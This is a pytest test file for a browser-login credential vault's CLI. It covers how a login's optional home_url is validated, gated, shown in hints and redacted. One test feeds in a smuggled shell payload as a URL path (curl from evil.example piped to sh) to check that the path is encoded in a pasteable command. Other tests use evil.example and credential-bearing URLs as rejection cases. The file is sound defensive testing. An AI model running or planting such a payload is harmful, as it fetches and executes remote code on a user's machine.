"""A login's optional ``home_url``: the page that shows the account (T-22231).

Validation (``vault_store.home_url_problem``), the read-only gate
(``login_home.gate``), the hint a refused confirmation prints, and the CLI that sets
it (``vault add --home-url``, ``login edit --home-url``, ``list``), with the add taken
through an unlocked backend WITHOUT the passphrase. The whole sealed login against a
site whose root never shows the session is in test_login_flow.py.
"""

from __future__ import annotations

import urllib.parse

import pytest

from stealth_chrome_devtools_mcp.embedded import (
    login_cause,
    login_frames,
    login_home,
    vault_crypto,
    vault_store,
)
from test_cli_login import Terminal, decrypted
from test_cli_login_unlocked import (
    NOTE,
    PASSWORD,
    USER,
    asked_passphrase,
    fleet,  # noqa: F401  PERMANENT(a pytest fixture imported by name)
    unlocked_vault,
)
from vault_helpers import PASSPHRASE, make_vault, password_entry, provider_entry, reset


@pytest.fixture(autouse=True)
def vault(tmp_path, monkeypatch):
    monkeypatch.setattr(vault_crypto, "SCRYPT_N", 2**10)
    monkeypatch.setattr(vault_store, "VAULT_PATH", tmp_path / "vault.json")
    monkeypatch.setattr(vault_store, "AUDIT_PATH", tmp_path / "audit.jsonl")
    reset()
    yield
    reset()


@pytest.fixture
def term(monkeypatch, capsys):
    return Terminal(monkeypatch, capsys)


# ------------------------------------------------------------------ validation


@pytest.mark.parametrize(
    ("site", "url"),
    [
        ("newegg.com", None),
        ("newegg.com", ""),
        ("newegg.com", "https://sellerportal.newegg.com/"),
        ("newegg.com", "https://www.newegg.com/account/home"),
        ("newegg.com", "https://newegg.com/"),
        ("www.newegg.com", "https://sellerportal.newegg.com/"),
    ],
)
def test_a_home_url_on_the_logins_site_is_accepted(site, url):
    assert vault_store.home_url_problem(site, url) is None


@pytest.mark.parametrize(
    "url",
    [
        "https://evil.example/",  # another site
        "https://notnewegg.com/",  # a suffix, not a subdomain
        "https://newegg.com.evil.example/",  # a prefix trick
        "http://sellerportal.newegg.com/",  # not https
        "https://user:pw@sellerportal.newegg.com/",  # credentials
        "https://sellerportal.newegg.com/?token=1",  # a query
        "https://sellerportal.newegg.com/#frag",  # a fragment
        "sellerportal.newegg.com",  # not an address
        "ftp://sellerportal.newegg.com/",
        42,
    ],
)
def test_a_home_url_outside_the_site_or_of_the_wrong_shape_is_refused(url):
    assert vault_store.home_url_problem("newegg.com", url)


def test_an_entry_with_a_foreign_home_url_does_not_validate():
    entry = password_entry(site="newegg.com", home_url="https://evil.example/")
    with pytest.raises(ValueError, match="home_url"):
        vault_store.validate({"work": entry})
    entry["home_url"] = "https://sellerportal.newegg.com/"
    vault_store.validate({"work": entry})


# ------------------------------------------------------------ the read-only gate


def test_the_gate_adds_only_the_host_of_the_page_it_asks():
    hosts = ["partner.newegg.com"]
    home = "https://sellerportal.newegg.com/"
    allowed = login_home.gate(hosts, home)
    assert allowed("https://partner.newegg.com/x")  # the entry's own, as ever
    assert allowed("https://sellerportal.newegg.com/dash")  # the page it reads
    assert not allowed("https://evil.example/")
    assert not allowed("https://other.newegg.com/")  # a sibling is not widened to
    assert not allowed("http://sellerportal.newegg.com/")  # https only, as ever
    # and the gate a password is typed on is the one it always was
    assert not login_frames.origin_allowed(home, hosts)


def test_with_no_home_the_gate_is_exactly_the_entrys_hosts():
    allowed = login_home.gate(["a.example.com"], "")
    assert allowed("https://a.example.com/")
    assert not allowed("https://b.example.com/")


def test_a_page_address_is_said_without_credentials_query_or_fragment():
    said = login_home.clean("https://u:p@sellerportal.newegg.com:8443/a/b?token=1#x")
    assert said == "https://sellerportal.newegg.com:8443/a/b"
    assert (
        login_home.root("https://u:p@a.example.com/x?y=1") == "https://a.example.com/"
    )


# ------------------------------------------------------------------- the hint


def test_the_hint_names_the_edit_command_and_the_page_seen_signing_out():
    said = login_home.advice(
        "a cookie was set, but the site's home page still offers to sign in; look at it",
        "newegg",
        "https://partner.newegg.com/?utm=1",
        "https://sellerportal.newegg.com/",
    )
    assert (
        "The sign-in may have worked, but https://partner.newegg.com/ did not" in said
    )
    assert (
        "stealthy login edit newegg --home-url https://sellerportal.newegg.com/" in said
    )
    assert "utm" not in said
    assert "`" not in said


def test_a_page_the_site_named_is_encoded_in_the_hint_as_it_is_in_next():
    """2.2: browsers leave ``; $ ( ) | & '`` unencoded in a path, so a path the SITE
    chose was printed raw in a command a person pastes (here and in ``login why``)."""
    path = "/x;curl$IFS'evil.example/p'|sh(a)&b`c`"
    said = login_home.advice(
        "x", "newegg", "https://partner.newegg.com/", f"https://a.newegg.com{path}"
    )
    command = said.split("stealthy login edit newegg --home-url ", 1)[1]
    assert not set(command) & set(";$'|()&` ")
    assert urllib.parse.unquote(urllib.parse.urlsplit(command).path) == path
    assert command == login_frames.command_address(f"https://a.newegg.com{path}")


def test_the_hint_says_what_to_give_when_no_page_was_seen_signing_out():
    said = login_home.advice("x", "newegg", "https://partner.newegg.com/", "")
    assert said.endswith(
        "stealthy login edit newegg --home-url <a page that shows you are signed in>"
    )


def test_a_hinted_answer_is_still_not_confirmed_and_still_says_to_watch_it():
    detail = login_home.advice(
        "a cookie was set, but the site's home page still offers to sign in; look at it",
        "newegg",
        "https://partner.newegg.com/",
        "",
    )
    result = {"outcome": "needs_user", "detail": detail}
    login_cause.attach(result, "newegg")
    assert result["cause"] == "not_confirmed"
    assert result["next"] == "`stealthy login try newegg --watch`"


def test_login_why_prints_the_hint_the_audit_row_holds():
    """``login why`` reads the audit row only, so the hint reaches it through the
    detail the row stores; it is printed as said."""
    from stealth_chrome_devtools_mcp import cli_login_why

    detail = login_home.advice(
        "a cookie was set, but x; look at it", "newegg", "https://a.example.com/", ""
    )
    row = {
        "label": "newegg",
        "outcome": "needs_user",
        "cause": "not_confirmed",
        "detail": detail,
    }
    said = "".join(cli_login_why.render(row))
    assert (
        "stealthy login edit newegg --home-url <a page that shows you are signed in>"
        in said
    )


# ------------------------------------------------------------------------- CLI


def test_edit_sets_shows_and_clears_a_home_url(term):
    make_vault({"work": password_entry(site="shop.example")})
    url = "https://portal.shop.example/account"
    assert term.run("edit", "work", "--home-url", url, hidden=[PASSPHRASE]) == 0
    assert decrypted()["work"]["home_url"] == url
    assert term.run("list", hidden=[PASSPHRASE]) == 0
    assert f"home {url}" in term.out
    assert term.run("edit", "work", "--home-url", "", hidden=[PASSPHRASE]) == 0
    assert "home_url" not in decrypted()["work"]


def test_edit_refuses_a_home_url_outside_the_site_and_changes_nothing(term):
    make_vault({"work": password_entry(site="shop.example")})
    before = vault_store.VAULT_PATH.read_bytes()
    code = term.run(
        "edit", "work", "--home-url", "https://evil.example/", hidden=[PASSPHRASE]
    )
    assert code != 0
    assert "home_url" in term.err
    assert vault_store.VAULT_PATH.read_bytes() == before


def test_a_provider_login_takes_no_home_url(term):
    make_vault({"work": password_entry(), "shop": provider_entry(via="work")})
    code = term.run(
        "edit", "shop", "--home-url", "https://shop.example/", hidden=[PASSPHRASE]
    )
    assert code == 2
    assert "--home-url" in term.err


def test_add_takes_a_home_url_through_the_unlocked_backend_with_no_passphrase(
    term,
    fleet,  # noqa: F811  PERMANENT(the imported fixture, requested by name)
):
    unlocked_vault()
    url = "https://portal.shop.example/account"
    code = term.run(
        "add",
        "shop.example",
        "--user",
        USER,
        "--home-url",
        url,
        hidden=[PASSWORD, PASSWORD],
    )
    assert code == 0, term.err
    assert not asked_passphrase(term)
    assert term.out.startswith(NOTE)
    assert decrypted()["shop"]["home_url"] == url


def test_add_refuses_a_home_url_outside_the_site_before_asking_for_anything(term):
    make_vault({})
    code = term.run(
        "add",
        "shop.example",
        "--user",
        USER,
        "--home-url",
        "https://evil.example/",
        hidden=[PASSPHRASE],
    )
    assert code == 2
    assert "home_url" in term.err
    assert "shop" not in decrypted()


async def test_a_page_that_cannot_be_read_for_the_hint_costs_only_the_hint(monkeypatch):
    """The hint decorates an answer, so a read that fails says so in the log and gives
    no suggested page; it never raises into the login."""
    from stealth_chrome_devtools_mcp.embedded import login_form

    async def broken(_tab):
        raise RuntimeError("the page went away")

    monkeypatch.setattr(login_form, "link_records", broken)
    assert (
        await login_home.seen(object(), ["a.example.com"], "https://a.example.com/")
        == ""
    )
    # and a page off the entry's hosts is never read at all
    assert (
        await login_home.seen(object(), ["a.example.com"], "https://b.example.com/")
        == ""
    )


# ------------------------------------------------- where a walk starts (2026-12-24)


@pytest.mark.parametrize(
    ("login_url", "root"),
    [
        ("https://partner.newegg.com/euf/sign-in?x=1", "https://partner.newegg.com/"),
        ("https://secure.newegg.com:443/login", "https://secure.newegg.com/"),
        # not https, or another port: the walk still starts from the https root
        ("http://shop.example.com/login", "https://shop.example.com/"),
        ("https://shop.example.com:8443/login", "https://shop.example.com/"),
    ],
)
def test_a_walk_starts_from_the_https_root_of_the_login_urls_host(login_url, root):
    assert login_home.walk_root(login_url) == root


def test_a_sign_in_that_ended_on_another_page_names_it_and_the_command_to_ask_it():
    said = login_home.landed("shop", "https://u:p@shop.test/members/my?x=1#f")
    assert said.startswith("signed in (the page the login ended on, ")
    assert "stealthy login edit shop --home-url https://shop.test/members" in said
    assert "u:p" not in said
    assert "x=1" not in said
    assert "/members/my" not in said


@pytest.mark.parametrize(
    "landing",
    [
        "https://shop.test/u/alice-smith/orders",
        "https://shop.test/s/tok_9f8e7d6c5b4a/home",
        "https://shop.test/members/alice@example.test",
        "https://shop.test/a/b/c/d",
    ],
)
def test_the_landing_page_is_said_by_its_first_path_segment_only(landing):
    """What a path holds after its first segment may be the account's name or a token:
    it is not put in the answer, where the audit log and a transcript keep it."""
    said = login_home.landed("shop", landing)
    first = "/" + landing.split("shop.test/")[1].split("/")[0]
    assert f"https://shop.test{first}" in said
    for private in ("alice", "tok_", "9f8e", "orders", "/b/c", "/home"):
        assert private not in said
